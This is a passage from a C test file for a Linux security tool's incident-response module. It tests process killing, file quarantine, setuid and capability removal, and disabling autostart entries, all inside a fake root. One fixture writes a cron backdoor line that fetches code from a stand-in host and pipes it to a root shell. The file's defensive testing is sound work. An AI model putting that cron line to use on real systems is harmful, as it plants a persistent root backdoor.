/* SPDX-License-Identifier: GPL-3.0-or-later */
/* test-respond.c — 處置與自動防護（respond/）的單元與情境測試：make -C pomelo-doctor/respond test
 *
 * 全部在假根目錄（POMELO_DOCTOR_ROOT）＋ POMELO_RESPOND_TEST 之下：偽 /proc、/etc、/home、/tmp、/var，外部指令只用 respond/test/fakes/ 的假指令
 * （systemctl、usermod、pomelo-firewall-helper、systemd-run、journalctl，只記錄）。沒有任何測試會碰真的 /etc、防火牆、systemd、帳號，
 * 也不呼叫 pkexec。行程測試只結束「測試自己啟動的」sleep／sh 子行程（waitpid 回收）；「可疑行程」是假 /proc 資料夾。
 * 每個處置至少：成功、還原成功、對象不符時拒絕、PID 重用被擋（行程）、符號連結被擋（檔案）、對話框逾時＝拒絕。 */
#ifndef DR_CORE_TEST
#define DR_CORE_TEST
#endif
#define _GNU_SOURCE
#include "../respond.h"
#include <dirent.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/xattr.h>

static int npass, nfail;
#define CHECK(c) do { if (c) npass++; else { nfail++; printf("  失敗：%s:%d  %s\n", __FILE__, __LINE__, #c); } } while (0)
#define SECTION(s) printf("== %s\n", s)

static char T[600], R[700], LOG[760], HERE[600], ST[700];
static const char *K1 = "AAAAC3NzaC1lZDI1NTE5AAAAIAcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcH", *F1 = "SHA256:gNSIRW+2Iyiuvsdp/bgjy38bvWHw6wQm3tuoXrl3WjQ";
static const char *K2 = "AAAAC3NzaC1lZDI1NTE5AAAAIAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgI", *F2 = "SHA256:GJ8X8ywwW/rSXwQ8sBu/2RYiz0+a2xNJMmsUwslS+RA";
static const char *K3 = "AAAAC3NzaC1lZDI1NTE5AAAAIAkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJCQkJ";

static void sh(const char *fmt, ...)
{
	char c[4000];
	va_list ap;
	va_start(ap, fmt);
	vsnprintf(c, sizeof c, fmt, ap);
	va_end(ap);
	if (system(c)) {}
}
static char *rd(const char *rel) { char p[1000]; snprintf(p, sizeof p, "%s%s", R, rel); return dr_slurp(p, NULL); }
static int has(const char *rel) { char p[1000]; struct stat st; snprintf(p, sizeof p, "%s%s", R, rel); return lstat(p, &st) == 0; }
static int contains(const char *rel, const char *n) { char *t = rd(rel); int r = t && strstr(t, n); free(t); return r; }
static int logged(const char *n) { char *t = dr_slurp(LOG, NULL); int r = t && strstr(t, n); free(t); return r; }
static int logcount(const char *n)
{
	char *t = dr_slurp(LOG, NULL);
	int k = 0;
	for (char *p = t; p && (p = strstr(p, n)); p += strlen(n)) k++;
	free(t);
	return k;
}
static unsigned modeof(const char *rel) { char p[1000]; struct stat st; snprintf(p, sizeof p, "%s%s", R, rel); return stat(p, &st) ? 0 : (unsigned)(st.st_mode & 07777); }
static void put(const char *rel, const char *content, int mode)
{
	char p[1000], d[1000];
	snprintf(p, sizeof p, "%s%s", R, rel);
	snprintf(d, sizeof d, "%s", p);
	char *sl = strrchr(d, '/');
	if (sl) { *sl = 0; sh("mkdir -p '%s'", d); }
	unlink(p);
	FILE *f = fopen(p, "w");
	if (f) { fputs(content, f); fclose(f); }
	chmod(p, (mode_t)mode);
}
static char *audit(void) { return rd("/var/lib/pomelo/respond/audit.log"); }
static int audit_has(const char *n) { char *t = audit(); int r = t && strstr(t, n); free(t); return r; }

static void mk_tree(const char *name)
{
	snprintf(T, sizeof T, "%s/%s", getenv("TESTTMP") ? getenv("TESTTMP") : "/tmp", name);
	snprintf(R, sizeof R, "%s/root", T);
	snprintf(LOG, sizeof LOG, "%s/cmd.log", T);
	snprintf(ST, sizeof ST, "%s/state", T);
	sh("chmod -R u+rwx '%s' 2>/dev/null; rm -rf '%s'; mkdir -p '%s'", T, T, T);
	sh("cd '%s' && mkdir -p root/etc/cron.d root/etc/systemd/system root/proc/net root/tmp root/usr/bin root/var/lib/dpkg/info root/home/u/.ssh root/home/evil root/etc/pomelo root/var/log state hist", T);
	sh("cd '%s'; : > '%s'; cp -r '%s/fakes' '%s/fakes'", R, LOG, HERE, T);
	put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nu:x:1000:1000:u:/home/u:/bin/bash\nevil:x:1001:1001:e:/home/evil:/bin/bash\nsvc:x:998:998::/var/lib/svc:/usr/sbin/nologin\n", 0644);
	put("/etc/shadow", "root:$6$aaa:19000:0:99999:7:::\nu:$6$bbb:19000:0:99999:7:::\nevil:$6$ccc:19000:0:99999:7:::\nsvc:!:19000:0:99999:7:::\n", 0640);
	setenv("POMELO_DOCTOR_ROOT", R, 1);
	setenv("POMELO_RESPOND_TEST", "1", 1);
	{ char b[700]; snprintf(b, sizeof b, "%s/fakes", T); setenv("POMELO_RESPOND_BIN", b, 1); }
	{ char b[700]; snprintf(b, sizeof b, "%s/hist", T); setenv("POMELO_DOCTOR_DIR", b, 1); }
	setenv("FAKE_ROOT", R, 1); setenv("FAKE_LOG", LOG, 1); setenv("FAKE_STATE", ST, 1);
	setenv("POMELO_IOC_CAPATTR", "user.pomelo_cap", 1);
	setenv("POMELO_RESPOND_UID", "1000", 1);
	unsetenv("POMELO_RESPOND_FIXTURE"); unsetenv("FAKE_FW_FAIL"); unsetenv("FAKE_USERMOD_FAIL");
}

static IFind mk(const char *id, const char *subject, const char *evidence, int pid, const char *user, const char *ip)
{
	IFind f;
	memset(&f, 0, sizeof f);
	snprintf(f.id, sizeof f.id, "%s", id);
	snprintf(f.subject, sizeof f.subject, "%s", subject);
	snprintf(f.evidence, sizeof f.evidence, "%s", evidence);
	snprintf(f.title, sizeof f.title, "測試：%s", id);
	snprintf(f.user, sizeof f.user, "%s", user ? user : "");
	snprintf(f.ip, sizeof f.ip, "%s", ip ? ip : "");
	f.pid = pid; f.sev = DR_SEV_HIGH; f.conf = 80;
	snprintf(f.key, sizeof f.key, "%s|%s|0000000000000000", id, subject);
	return f;
}

/* 執行並收輸出；回傳 rsp_exec 的結果 */
static char OUT[8000];
static int run_exec(const IFind *f, int act, const char *obj, const char *bind)
{
	char *buf = NULL;
	size_t bl = 0;
	FILE *m = open_memstream(&buf, &bl);
	int rc = rsp_exec(f, act, obj, bind, NULL, m);
	fclose(m);
	snprintf(OUT, sizeof OUT, "%s", buf ? buf : "");
	free(buf);
	return rc;
}
static int run_exec_ttl(const IFind *f, int act, const char *obj, int ttl, int autob)
{
	char *buf = NULL;
	size_t bl = 0;
	FILE *m = open_memstream(&buf, &bl);
	ROpt o = { ttl, autob };
	int rc = rsp_exec(f, act, obj, NULL, &o, m);
	fclose(m);
	snprintf(OUT, sizeof OUT, "%s", buf ? buf : "");
	free(buf);
	return rc;
}
static int run_restore(const char *rid)
{
	char *buf = NULL;
	size_t bl = 0;
	FILE *m = open_memstream(&buf, &bl);
	int rc = rsp_restore(rid, m);
	fclose(m);
	snprintf(OUT, sizeof OUT, "%s", buf ? buf : "");
	free(buf);
	return rc;
}
static int out_ok(void) { return strstr(OUT, "RES\tok\t") != NULL; }
static int out_refuse(void) { return strstr(OUT, "RES\trefuse\t") != NULL; }
static char RID[64];
static const char *out_rid(void)
{
	RID[0] = 0;
	const char *p = strstr(OUT, "RES\tok\t");
	if (p) sscanf(p + 7, "%63[^\t]", RID);
	return RID;
}
static RPlan plan(const IFind *f, int act, const char *obj) { RPlan p; rsp_plan(f, act, obj, &p); return p; }

/* 假 /proc/<pid>：starttime、comm、uid、exe 連結 */
static void fake_proc(long pid, const char *comm, unsigned long long start, int uid, const char *exe, unsigned flags, int ppid)
{
	char p[1000], c[1000];
	snprintf(p, sizeof p, "/proc/%ld/stat", pid);
	snprintf(c, sizeof c, "%ld (%s) S %d 1 1 0 -1 %u 0 0 0 0 0 0 0 0 20 0 1 0 %llu 0 0\n", pid, comm, ppid, flags, start);
	put(p, c, 0644);
	snprintf(p, sizeof p, "/proc/%ld/status", pid);
	snprintf(c, sizeof c, "Name:\t%s\nUid:\t%d\t%d\t%d\t%d\n", comm, uid, uid, uid, uid);
	put(p, c, 0644);
	snprintf(p, sizeof p, "/proc/%ld/cmdline", pid);
	put(p, "/tmp/payload\n", 0644);
	snprintf(p, sizeof p, "%s/proc/%ld/exe", R, pid);
	unlink(p);
	if (exe && exe[0] && symlink(exe, p)) {}
}
static pid_t spawn_sleep(void)
{
	pid_t p = fork();
	if (p == 0) { execl("/bin/sleep", "sleep", "300", (char *)NULL); _exit(127); }
	return p;
}
static pid_t spawn_stubborn(void)
{
	pid_t p = fork();
	if (p == 0) { execl("/bin/sh", "sh", "-c", "trap '' TERM; while :; do sleep 1; done", (char *)NULL); _exit(127); }
	return p;
}
static int alive(pid_t p) { int st; return waitpid(p, &st, WNOHANG) == 0; }
static void reap(pid_t p) { kill(p, SIGKILL); int st; waitpid(p, &st, 0); }

/* ---------------------------------------------------------------- 各區段 */

static void t_objects(void)
{
	SECTION("證據導出的對象與按鈕");
	mk_tree("resp-obj");
	RObj o[8];
	IFind f = mk("intr.proc.tmpexec", "/tmp/x", "PID 4242 evil（uid 1001）/tmp/x｜bash", 4242, "uid1001", "");
	CHECK(rsp_objects(&f, RA_KILL, o, 8) == 1 && !strcmp(o[0].val, "4242"));
	CHECK(rsp_objects(&f, RA_QUAR, o, 8) == 1 && !strcmp(o[0].val, "/tmp/x"));
	CHECK(rsp_objects(&f, RA_LOCK, o, 8) == 0 && rsp_objects(&f, RA_REMKEY, o, 8) == 0 && rsp_objects(&f, RA_BLOCKIP, o, 8) == 0);
	IFind h = mk("intr.proc.hidden", "x", "pid 9", 9, "", "");
	CHECK(rsp_objects(&h, RA_KILL, o, 8) == 0);
	IFind init = mk("intr.proc.tmpexec", "/tmp/x", "PID 1 init", 1, "", "");
	CHECK(rsp_objects(&init, RA_KILL, o, 8) == 0);
	IFind multi = mk("intr.ioc.rootnet.web", "x", "PID 301 sh（uid 0）a｜b\nPID 302 curl（uid 0）c｜d", 301, "", "");
	CHECK(rsp_objects(&multi, RA_KILL, o, 8) == 2 && !strcmp(o[0].val, "301") && !strcmp(o[1].val, "302"));
	IFind sw = mk("intr.ioc.suid.writable", "x", "/usr/local/bin/xx（4777）\n/opt/y/zz（6755）", 0, "", "");
	CHECK(rsp_objects(&sw, RA_UNSUID, o, 8) == 2 && !strcmp(o[1].val, "/opt/y/zz"));
	CHECK(rsp_objects(&sw, RA_QUAR, o, 8) == 2);
	IFind cp = mk("intr.ioc.caps.user", "x", "/tmp/py = cap_setuid,cap_dac_override", 0, "", "");
	CHECK(rsp_objects(&cp, RA_NOCAP, o, 8) == 1 && !strcmp(o[0].val, "/tmp/py"));
	IFind ck = mk("intr.ioc.caps.known", "x", "/usr/bin/ping = cap_net_raw", 0, "", "");
	CHECK(rsp_objects(&ck, RA_NOCAP, o, 8) == 0);
	IFind un = mk("intr.unit.mimic", "/etc/systemd/system/sshd-x.service", "/etc/systemd/system/sshd-x.service", 0, "", "");
	CHECK(rsp_objects(&un, RA_DISABLE, o, 8) == 1);
	IFind ig = mk("intr.integ.config", "x", "/etc/ssh/sshd_config", 0, "", "");
	CHECK(rsp_objects(&ig, RA_QUAR, o, 8) == 0 && rsp_objects(&ig, RA_DISABLE, o, 8) == 0);
	IFind ac = mk("intr.acct.uid0", "toor", "/etc/passwd：toor uid=0 shell=/bin/sh", 0, "toor", "");
	CHECK(rsp_objects(&ac, RA_LOCK, o, 8) == 1 && !strcmp(o[0].val, "toor"));
	CHECK(rsp_objects(&ac, RA_QUAR, o, 8) == 0);
	IFind bad = mk("intr.acct.new", "x", "x", 0, "a b;c", "");
	CHECK(rsp_objects(&bad, RA_LOCK, o, 8) == 0);
	IFind ky = mk("intr.keys.new", "u|SHA256:abc", "/home/u/.ssh/authorized_keys ssh-ed25519 SHA256:abc", 0, "u", "");
	CHECK(rsp_objects(&ky, RA_REMKEY, o, 8) == 1 && !strcmp(o[0].val, "u|SHA256:abc"));
	IFind ky2 = mk("intr.keys.new", "u|abc", "x", 0, "u", "");
	CHECK(rsp_objects(&ky2, RA_REMKEY, o, 8) == 0);
	IFind ip = mk("intr.net.minerport", "x", "x", 0, "", "203.0.113.9");
	CHECK(rsp_objects(&ip, RA_BLOCKIP, o, 8) == 1);
	IFind ip2 = mk("intr.net.minerport", "x", "x", 0, "", "1.2.3.4;rm");
	CHECK(rsp_objects(&ip2, RA_BLOCKIP, o, 8) == 0);
	IFind dot = mk("intr.ioc.exploitfile", "x", "/tmp/../etc/passwd\n/tmp//a\n/tmp/./b\n/ok/file", 0, "", "");
	CHECK(rsp_objects(&dot, RA_QUAR, o, 8) == 1 && !strcmp(o[0].val, "/ok/file"));
	int acts[RA_N];
	CHECK(rsp_offered(&f, acts, RA_N) == 2 && acts[0] == RA_KILL && acts[1] == RA_QUAR);
	CHECK(rsp_offered(&ig, acts, RA_N) == 0);
	char h1[17], h2[17];
	rsp_handle(&f, h1); rsp_handle(&h, h2);
	CHECK(rsp_valid_handle(h1) && strcmp(h1, h2) && strlen(h1) == 16);
	CHECK(!rsp_valid_handle("../etc/passwd") && !rsp_valid_handle("ABCDEF0123456789") && !rsp_valid_handle("abc") && !rsp_valid_handle(NULL));
	CHECK(rsp_act_from_name("quarantine") == RA_QUAR && rsp_act_from_name("rm") == -1 && rsp_act_from_name(NULL) == -1);
	for (int a = 0; a < RA_N; a++) CHECK(rsp_act_from_name(rsp_act_name(a)) == a);
}

static void t_kill(void)
{
	SECTION("終止行程：先驗證再用 pidfd；PID 重用被擋；SIGTERM 不理會才需要再次確認 SIGKILL");
	mk_tree("resp-kill");
	pid_t c = spawn_sleep();
	char ev[300], pids[16];
	snprintf(pids, sizeof pids, "%d", (int)c);
	snprintf(ev, sizeof ev, "PID %d evilbin（uid 1001）/tmp/x｜bash", (int)c);
	fake_proc(c, "evilbin", 777001, 1001, "/tmp/x", 0, 1);
	IFind f = mk("intr.proc.tmpexec", "/tmp/x", ev, c, "uid1001", "");
	RPlan p = plan(&f, RA_KILL, NULL);
	CHECK(p.ok && !strcmp(p.bind, "777001") && !p.restorable && strstr(p.what, "SIGTERM") && p.undo[0] && p.side[0]);
	CHECK(!plan(&f, RA_KILL, "99999").ok);
	/* 缺少 bind、bind 不符（PID 被重用）：拒絕，行程還活著 */
	CHECK(run_exec(&f, RA_KILL, NULL, NULL) != 0 && out_refuse() && alive(c));
	CHECK(run_exec(&f, RA_KILL, NULL, "123456") != 0 && out_refuse() && strstr(OUT, "不是你確認時看到的") && alive(c));
	/* 重用：同 PID 現在是別的行程（名稱、uid 不同） */
	fake_proc(c, "othername", 777001, 1001, "/tmp/x", 0, 1);
	CHECK(run_exec(&f, RA_KILL, NULL, "777001") != 0 && strstr(OUT, "名稱") && alive(c));
	fake_proc(c, "evilbin", 777001, 0, "/tmp/x", 0, 1);
	CHECK(run_exec(&f, RA_KILL, NULL, "777001") != 0 && strstr(OUT, "uid") && alive(c));
	fake_proc(c, "evilbin", 777001, 1001, "/usr/bin/other", 0, 1);
	IFind f2 = mk("intr.proc.tmpexec", "/tmp/x", "", c, "uid1001", "");   /* 證據沒有 PID 行：改比對 subject 與 exe */
	CHECK(run_exec(&f2, RA_KILL, NULL, "777001") != 0 && strstr(OUT, "執行檔") && alive(c));
	fake_proc(c, "evilbin", 777001, 1001, "/tmp/x", 0, 1);
	CHECK(run_exec(&f, RA_KILL, "4242", "777001") != 0 && strstr(OUT, "不在這筆證據") && alive(c));
	CHECK(!audit_has("done\tkill"));
	/* 成功 */
	CHECK(run_exec(&f, RA_KILL, NULL, "777001") == 0 && out_ok() && strstr(OUT, "已結束"));
	CHECK(!alive(c));
	CHECK(audit_has("intent\tkill") && audit_has("done\tkill") && audit_has(pids));
	const char *rid = out_rid();
	RRec rr[10];
	int n = rsp_records(rr, 10);
	CHECK(n == 1 && rr[0].act == RA_KILL && !rr[0].restorable && !strcmp(rr[0].status, "done"));
	CHECK(run_restore(rid) != 0 && strstr(OUT, "無法還原"));
	/* 行程已不存在 */
	CHECK(run_exec(&f, RA_KILL, NULL, "777001") != 0);
	/* 不處理核心執行緒、Pomelo 自己、自己與上層 */
	IFind k = mk("intr.proc.miner", "/usr/bin/kw", "PID 5001 kworker（uid 0）x｜y", 5001, "", "");
	fake_proc(5001, "kworker", 5, 0, "", 0x00200000u, 2);
	CHECK(run_exec(&k, RA_KILL, NULL, "5") != 0 && strstr(OUT, "核心執行緒"));
	IFind pm = mk("intr.proc.miner", "/usr/bin/pomelo-compositor", "PID 5002 pomelo-compositor（uid 1000）x｜y", 5002, "", "");
	fake_proc(5002, "pomelo-compositor", 6, 1000, "/usr/bin/pomelo-compositor", 0, 1);
	CHECK(run_exec(&pm, RA_KILL, NULL, "6") != 0 && strstr(OUT, "Pomelo"));
	char ev3[200];
	snprintf(ev3, sizeof ev3, "PID %d me（uid 1000）x｜y", (int)getpid());
	IFind me = mk("intr.proc.miner", "/usr/bin/me", ev3, getpid(), "", "");
	fake_proc(getpid(), "me", 9, 1000, "/usr/bin/me", 0, 1);
	CHECK(run_exec(&me, RA_KILL, NULL, "9") != 0 && strstr(OUT, "自己"));
	/* SIGTERM 不理會：回報「仍在執行」，不自動 SIGKILL；再次確認（kill9）才強制結束 */
	pid_t s = spawn_stubborn();
	usleep(200000);
	char ev4[200];
	snprintf(ev4, sizeof ev4, "PID %d stub（uid 1001）x｜y", (int)s);
	fake_proc(s, "stub", 888, 1001, "/tmp/stub", 0, 1);
	IFind sf = mk("intr.proc.tmpexec", "/tmp/stub", ev4, s, "uid1001", "");
	CHECK(run_exec(&sf, RA_KILL, NULL, "888") == 0 && strstr(OUT, "還在執行") && alive(s));
	RPlan p9 = plan(&sf, RA_KILL9, NULL);
	CHECK(p9.ok && p9.need_second && strstr(p9.what, "SIGKILL"));
	CHECK(run_exec(&sf, RA_KILL9, NULL, "889") != 0 && alive(s));
	CHECK(run_exec(&sf, RA_KILL9, NULL, "888") == 0 && out_ok());
	usleep(100000);
	CHECK(!alive(s));
	reap(s);
}

static void t_quarantine(void)
{
	SECTION("隔離檔案：複製加驗證、原檔移走、可還原；符號連結、套件檔案、對象不符被擋");
	mk_tree("resp-quar");
	put("/tmp/evil", "#!/bin/sh\necho pwned\n", 0755);
	char hex[65];
	{ char p[900]; snprintf(p, sizeof p, "%s/tmp/evil", R); intr_file_sha256(p, hex, NULL); }
	IFind f = mk("intr.ioc.exploitfile", "/tmp/evil", "/tmp/evil（linpeas）", 0, "", "");
	RPlan p = plan(&f, RA_QUAR, NULL);
	CHECK(p.ok && p.restorable && strstr(p.what, "000") && strstr(p.what, "不會刪除") && p.side[0] && p.undo[0] && !strncmp(p.bind, hex, 16));
	CHECK(!plan(&f, RA_QUAR, "/etc/passwd").ok);
	/* 對象不符 */
	CHECK(run_exec(&f, RA_QUAR, "/etc/passwd", NULL) != 0 && out_refuse() && has("/etc/passwd"));
	/* 檔案在確認後被換掉：bind 不符 */
	CHECK(run_exec(&f, RA_QUAR, NULL, "deadbeefdeadbeef") != 0 && strstr(OUT, "與你確認時看到的不同") && has("/tmp/evil"));
	/* 成功 */
	CHECK(run_exec(&f, RA_QUAR, NULL, p.bind) == 0 && out_ok());
	CHECK(!has("/tmp/evil"));
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	DIR *d;
	char qd[900], qp[1200];
	snprintf(qd, sizeof qd, "%s/var/lib/pomelo/quarantine", R);
	d = opendir(qd);
	int found = 0;
	char qname[200] = "";
	struct dirent *e;
	while (d && (e = readdir(d))) if (e->d_name[0] != '.') { found++; snprintf(qname, sizeof qname, "%s", e->d_name); }
	if (d) closedir(d);
	char h12[13];
	snprintf(h12, sizeof h12, "%.12s", hex);
	CHECK(found == 1 && strchr(qname, '-') && strstr(qname, h12));
	snprintf(qp, sizeof qp, "/var/lib/pomelo/quarantine/%s/data", qname);
	CHECK(has(qp) && modeof(qp) == 0600 && contains(qp, "pwned"));
	snprintf(qp, sizeof qp, "/var/lib/pomelo/quarantine/%s", qname);
	CHECK(modeof(qp) == 0700 && modeof("/var/lib/pomelo/quarantine") == 0700);
	snprintf(qp, sizeof qp, "/var/lib/pomelo/quarantine/%s/meta.json", qname);
	CHECK(contains(qp, "\"path\": \"/tmp/evil\"") && contains(qp, hex) && contains(qp, "\"mode\": \"0755\""));
	CHECK(audit_has("done\tquarantine") && audit_has("/tmp/evil"));
	/* 還原：位置已有檔案就拒絕、不覆蓋 */
	put("/tmp/evil", "another", 0644);
	CHECK(run_restore(rid) != 0 && strstr(OUT, "不覆蓋") && contains("/tmp/evil", "another"));
	{ char p2[900]; snprintf(p2, sizeof p2, "%s/tmp/evil", R); unlink(p2); }
	CHECK(run_restore(rid) == 0 && out_ok());
	CHECK(contains("/tmp/evil", "pwned") && modeof("/tmp/evil") == 0755);
	CHECK(run_restore(rid) != 0 && strstr(OUT, "restored"));
	/* 隔離副本被竄改：拒絕還原 */
	put("/tmp/evil2", "payload2", 0600);
	IFind f2 = mk("intr.ioc.exploitfile", "/tmp/evil2", "/tmp/evil2", 0, "", "");
	CHECK(run_exec(&f2, RA_QUAR, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	{ char cmd[1500]; snprintf(cmd, sizeof cmd, "for q in '%s'/var/lib/pomelo/quarantine/*; do grep -l payload2 $q/data >/dev/null 2>&1 && echo tampered >> $q/data; done", R); sh("%s", cmd); }
	CHECK(run_restore(rid) != 0 && strstr(OUT, "雜湊") && !has("/tmp/evil2"));
	/* 符號連結：檔案本身、路徑中的資料夾 */
	put("/tmp/realtarget", "secret", 0644);
	{ char l[900]; snprintf(l, sizeof l, "%s/tmp/link", R); if (symlink("/tmp/realtarget", l)) {} }
	IFind fl = mk("intr.ioc.exploitfile", "/tmp/link", "/tmp/link", 0, "", "");
	CHECK(run_exec(&fl, RA_QUAR, NULL, NULL) != 0 && strstr(OUT, "符號連結") && has("/tmp/realtarget"));
	sh("mkdir -p '%s/tmp/real' && echo x > '%s/tmp/real/f' && ln -s real '%s/tmp/dirlink'", R, R, R);
	IFind fd = mk("intr.ioc.exploitfile", "/tmp/dirlink/f", "/tmp/dirlink/f", 0, "", "");
	CHECK(run_exec(&fd, RA_QUAR, NULL, NULL) != 0 && out_refuse() && has("/tmp/real/f"));
	/* 資料夾、不存在、套件擁有的檔案 */
	IFind fdir = mk("intr.ioc.exploitfile", "/tmp/real", "/tmp/real", 0, "", "");
	CHECK(run_exec(&fdir, RA_QUAR, NULL, NULL) != 0 && strstr(OUT, "不是一般檔案"));
	IFind fno = mk("intr.ioc.exploitfile", "/tmp/nothere", "/tmp/nothere", 0, "", "");
	CHECK(run_exec(&fno, RA_QUAR, NULL, NULL) != 0 && strstr(OUT, "找不到"));
	put("/usr/bin/pkgfile", "ELF", 0755);
	put("/var/lib/dpkg/info/pkg1.list", "/usr/bin/pkgfile\n", 0644);
	IFind fp = mk("intr.ioc.suid.replaced", "/usr/bin/pkgfile", "/usr/bin/pkgfile（2026-12-01）", 0, "", "");
	CHECK(run_exec(&fp, RA_QUAR, NULL, NULL) != 0 && strstr(OUT, "套件") && strstr(OUT, "重新安裝") && has("/usr/bin/pkgfile"));
	CHECK(!plan(&fp, RA_QUAR, NULL).ok && strstr(plan(&fp, RA_QUAR, NULL).refuse, "reinstall"));
	/* 稽核日誌寫不進去：fail closed，原檔不動 */
	put("/tmp/evil3", "e3", 0644);
	IFind f3 = mk("intr.ioc.exploitfile", "/tmp/evil3", "/tmp/evil3", 0, "", "");
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); unlink(a); mkdir(a, 0755); }
	CHECK(run_exec(&f3, RA_QUAR, NULL, NULL) != 0 && strstr(OUT, "稽核日誌") && has("/tmp/evil3"));
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); rmdir(a); }
	CHECK(run_exec(&f3, RA_QUAR, NULL, NULL) == 0 && !has("/tmp/evil3"));
	/* 特殊位置不處理 */
	IFind fproc = mk("intr.ioc.exploitfile", "/proc/1/environ", "/proc/1/environ", 0, "", "");
	CHECK(run_exec(&fproc, RA_QUAR, NULL, NULL) != 0 && out_refuse());
	/* capability 一併記錄與移除（user.* xattr 取代 security.capability） */
	put("/tmp/capf", "c", 0755);
	{ char cp[900]; snprintf(cp, sizeof cp, "%s/tmp/capf", R); unsigned char cv[] = { 1, 0, 0, 2, 0xff, 0xff, 0, 0, 0, 0, 0, 0 }; int xs = setxattr(cp, "user.pomelo_cap", cv, sizeof cv, 0);
	if (xs == 0) {
		IFind fc = mk("intr.ioc.caps.user", "/tmp/capf", "/tmp/capf = cap_setuid", 0, "", "");
		CHECK(run_exec(&fc, RA_QUAR, NULL, NULL) == 0);
		char r2[64]; snprintf(r2, sizeof r2, "%s", out_rid());
		CHECK(run_restore(r2) == 0 && getxattr(cp, "user.pomelo_cap", cv, sizeof cv) == (ssize_t)sizeof cv);
	} else { CHECK(1); CHECK(1); } }
}

static void t_perm(void)
{
	SECTION("拿掉 setuid／setgid 與 capability：記錄原值、可還原、符號連結與已改過的不覆蓋");
	mk_tree("resp-perm");
	put("/usr/local/bin/rootsh", "x", 04755);
	IFind f = mk("intr.ioc.suid.writable", "/usr/local/bin/rootsh", "/usr/local/bin/rootsh（4755）", 0, "", "");
	RPlan p = plan(&f, RA_UNSUID, NULL);
	CHECK(p.ok && p.restorable && strstr(p.what, "0755") && p.undo[0]);
	CHECK(run_exec(&f, RA_UNSUID, "/bin/su", NULL) != 0 && modeof("/usr/local/bin/rootsh") == 04755);
	CHECK(run_exec(&f, RA_UNSUID, NULL, NULL) == 0 && out_ok() && modeof("/usr/local/bin/rootsh") == 0755);
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(run_exec(&f, RA_UNSUID, NULL, NULL) != 0 && strstr(OUT, "已經沒有"));
	CHECK(run_restore(rid) == 0 && modeof("/usr/local/bin/rootsh") == 04755);
	/* 還原前使用者又改過權限：不覆蓋 */
	CHECK(run_exec(&f, RA_UNSUID, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	{ char q[900]; snprintf(q, sizeof q, "%s/usr/local/bin/rootsh", R); chmod(q, 0700); }
	CHECK(run_restore(rid) != 0 && strstr(OUT, "被改過") && modeof("/usr/local/bin/rootsh") == 0700);
	/* 檔案被換成另一個 inode：不還原 */
	{ char q[900]; snprintf(q, sizeof q, "%s/usr/local/bin/rootsh", R); chmod(q, 0755); }
	put("/usr/local/bin/rootsh", "x", 04755);
	IFind f1 = mk("intr.ioc.suid.writable", "/usr/local/bin/rootsh", "/usr/local/bin/rootsh（4755）", 0, "", "");
	CHECK(run_exec(&f1, RA_UNSUID, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	{ char q[900], q2[900]; snprintf(q, sizeof q, "%s/usr/local/bin/rootsh", R); snprintf(q2, sizeof q2, "%s.keep", q); if (link(q, q2)) {} unlink(q); }   /* 留著舊的連結，避免 inode 編號被新檔重用 */
	put("/usr/local/bin/rootsh", "new", 0755);
	CHECK(run_restore(rid) != 0 && strstr(OUT, "另一個檔案"));
	/* 符號連結 */
	put("/usr/local/bin/real", "r", 04755);
	{ char l[900]; snprintf(l, sizeof l, "%s/usr/local/bin/lnk", R); if (symlink("real", l)) {} }
	IFind fl = mk("intr.ioc.suid.odd", "/usr/local/bin/lnk", "/usr/local/bin/lnk（4755）", 0, "", "");
	CHECK(run_exec(&fl, RA_UNSUID, NULL, NULL) != 0 && strstr(OUT, "符號連結") && modeof("/usr/local/bin/real") == 04755);
	/* setgid 一併拿掉、其他權限不變 */
	put("/usr/local/bin/sg", "x", 06750);
	IFind fg = mk("intr.ioc.suid.recent", "/usr/local/bin/sg", "/usr/local/bin/sg（6750）", 0, "", "");
	CHECK(run_exec(&fg, RA_UNSUID, NULL, NULL) == 0 && modeof("/usr/local/bin/sg") == 0750);
	/* capability */
	put("/tmp/py", "p", 0755);
	char cp[900];
	snprintf(cp, sizeof cp, "%s/tmp/py", R);
	unsigned char cv[] = { 1, 0, 0, 2, 0x40, 0, 0, 0, 0, 0, 0, 0 };
	if (setxattr(cp, "user.pomelo_cap", cv, sizeof cv, 0) == 0) {
		IFind fc = mk("intr.ioc.caps.user", "/tmp/py", "/tmp/py = cap_setuid", 0, "", "");
		CHECK(plan(&fc, RA_NOCAP, NULL).ok);
		CHECK(run_exec(&fc, RA_NOCAP, NULL, NULL) == 0 && getxattr(cp, "user.pomelo_cap", cv, sizeof cv) < 0);
		snprintf(rid, sizeof rid, "%s", out_rid());
		CHECK(run_exec(&fc, RA_NOCAP, NULL, NULL) != 0 && strstr(OUT, "已經沒有"));
		CHECK(run_restore(rid) == 0 && getxattr(cp, "user.pomelo_cap", cv, sizeof cv) == (ssize_t)sizeof cv);
		CHECK(run_restore(rid) != 0);
		{ char l[900]; snprintf(l, sizeof l, "%s/tmp/pylink", R); if (symlink("py", l)) {} }
		IFind fcl = mk("intr.ioc.caps.user", "/tmp/pylink", "/tmp/pylink = cap_setuid", 0, "", "");
		CHECK(run_exec(&fcl, RA_NOCAP, NULL, NULL) != 0 && strstr(OUT, "符號連結"));
	} else { for (int i = 0; i < 6; i++) CHECK(1); }
}

static void t_disable(void)
{
	SECTION("停用自動啟動項目：檔案搬到備份區、systemd 單元停用並記錄狀態、cron 行加註解；可還原");
	mk_tree("resp-dis");
	put("/etc/cron.d/backdoor", "* * * * * root curl http://x/y | sh\n", 0644);
	IFind f = mk("intr.cron", "/etc/cron.d/backdoor", "/etc/cron.d/backdoor\n* * * * * root curl http://x/y | sh", 0, "", "");
	RPlan p = plan(&f, RA_DISABLE, NULL);
